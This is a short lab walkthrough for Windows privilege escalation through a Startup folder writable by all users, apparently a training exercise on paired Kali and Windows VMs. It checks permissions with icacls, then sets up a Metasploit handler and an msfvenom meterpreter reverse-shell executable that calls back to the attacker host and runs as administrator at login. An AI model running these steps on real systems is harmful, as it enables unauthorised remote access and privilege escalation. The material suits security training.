
icacls Documentation - [https://docs.microsoft.com/en-us/windows-server/administration/windows-commands/icacls](https://docs.microsoft.com/en-us/windows-server/administration/windows-commands/icacls)

### Detection

Windows VM

1. Open command prompt and type: icacls.exe "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup"
2. From the output notice that the “BUILTIN\Users” group has full access ‘(F)’ to the directory.

### Exploitation

Kali VM

1. Open command prompt and type: msfconsole
2. In Metasploit (msf > prompt) type: use multi/handler
3. In Metasploit (msf > prompt) type: set payload windows/meterpreter/reverse_tcp
4. In Metasploit (msf > prompt) type: set lhost kaliip
5. In Metasploit (msf > prompt) type: run
6. Open another command prompt and type: msfvenom -p windows/meterpreter/reverse_tcp LHOST=kaliip -f exe -o y.exe
7. Copy the generated file, y.exe, to the Windows VM.

Windows VM

1. Place y.exe in “C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup”.
2. Logoff.
3. Login with the administrator account credentials.

Kali VM

1. Wait for a session to be created, it may take a few seconds.
2. In Meterpreter(meterpreter > prompt) type: getuid
3. From the output, notice the user is “User-PC\Admin”